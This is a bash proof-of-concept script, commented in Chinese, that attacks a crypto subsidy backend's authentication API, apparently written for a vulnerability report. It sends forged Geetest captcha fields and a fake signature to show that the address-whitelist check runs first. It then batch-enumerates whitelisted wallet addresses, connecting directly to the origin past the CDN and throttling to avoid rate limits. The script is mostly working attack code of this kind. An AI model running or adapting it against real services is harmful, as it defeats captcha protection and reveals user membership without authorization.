#!/usr/bin/env bash
# 白名单前置 oracle：判定「地址白名单」是否被放在 Geetest / 签名校验之前，并批量枚举白名单成员
# 用法：bash whitelist_oracle.sh https://<TARGET> addr.txt
#   <TARGET> 为 API 基址（实测目标即补贴后端域名）
#   addr.txt 每行一个 0x + 40 hex 的 EVM 地址
# 关键前提：--noproxy '*' 直连源站。本类站点多挂 TencentEdgeOne / CDN，
#           经本机或平台代理会拿到代理页 / TLS 重置，造成假阴性。

T=${1:?base url}
LIST=${2:-addr.txt}
CURL="curl -sk --noproxy '*' --http1.1 -m 15"

echo '=== Step 0 语法对照：证明 addressNotWhitelisted 是白名单分支而非格式报错 ==='
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -d '{"address":"0x123"}'
# 期望：参数校验类错误（message 不是 error.addressNotWhitelisted）。
# 说明：地址必须是 0x+40hex，否则走的是格式校验分支；对格式合法地址才回白名单判定。

ADDR=0x489D77c93a63051871454CC5eFD8AD338346fCa0

echo '=== Step 1 非白名单地址定性（无验证码、无签名） ==='
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -d "{\"address\":\"$ADDR\"}"
# 期望：400 {"message":"error.addressNotWhitelisted","error":"Bad Request","statusCode":400}

echo '=== Step 2 校验顺序判定：带明显伪造的 Geetest 五字段 ==='
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -d "{
    \"address\":\"$ADDR\",
    \"captchaId\":\"5a99dff4665bf41fe4460048d75f1ef7\",
    \"captchaOutput\":\"forged\",
    \"genTime\":\"forged\",
    \"lotNumber\":\"forged\",
    \"passToken\":\"forged\"
  }"
# 仍返回 error.addressNotWhitelisted（而非验证码/Geetest 错误）
#   -> 白名单校验排在 Geetest 之前，验证码对枚举没有任何拦截作用
# 若返回验证码类错误 -> 该端点校验顺序正常，改试 /v1/auth/login 面（Step 3）再判定

echo '=== Step 3 login 面：先白名单后签名 ==='
SIG="0x$(printf 'a%.0s' $(seq 1 130))"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/login" \
  -H 'Content-Type: application/json' -d "{\"address\":\"$ADDR\",\"signature\":\"$SIG\"}"
# 期望：400 error.addressNotWhitelisted，且响应体无 accessToken/refreshToken 字段
# -> 签名与验证码都没被先校验，说明攻击者不需要签就能探白名单

echo '=== Step 4 批量枚举（0.4s 间隔，观察是否出现 429 / 验证码挑战） ==='
OUT=$(mktemp)
while read -r a; do
  [ -z "$a" ] && continue
  code=$($CURL -o "$OUT" -w '%{http_code}' -X POST "$T/v1/auth/nonce" \
        -H 'Content-Type: application/json' -d "{\"address\":\"$a\"}")
  msg=$(sed -n 's/.*"message":"\([^"]*\)".*/\1/p' "$OUT")
  echo -e "$a\t$code\t$msg"
  sleep 0.4
done < "$LIST"
rm -f "$OUT"

# 判读
#  - 400 + error.addressNotWhitelisted  -> 该地址不在白名单（确定判定）
#  - 200 且出现 nonce                   -> 命中白名单，记录之；随后可正常签名换 token
#  - 429 / 验证码挑战                   -> 目标有频控或在某阈值后启用了反自动化，降速
#
# 局限（不要在报告里越界）
#  - 白名单是硬门禁：未命中就拿不到 nonce 与 access/refresh token，
#    因此无法进一步验证「签名恢复地址 == 声明地址」是否强制、也无法做账户接管。
#  - 本漏洞的落点是「验证码这一反自动化控制对地址枚举完全失效」+「白名单成员关系可被匿名判定」。
#
# 失败时的常见原因
#  1) 走了代理：返回代理页 / TLS reset / 403（CDN 按源 IP 掐断）-> 加 --noproxy '*' 并确认解析到源站
#  2) 地址格式不对（非 0x+40hex）：落到参数校验分支，看不到 error.addressNotWhitelisted
#  3) 端点/字段名猜错：captcha 字段名随实现不同（如 captchaVerifyParam / geetest_*），
#     应以目标前端 bundle 或抓包为准，不要硬用本条的字段名
#  4) 只打 nonce 就下结论：务必再打一次 login，两处都能证明顺序才算完整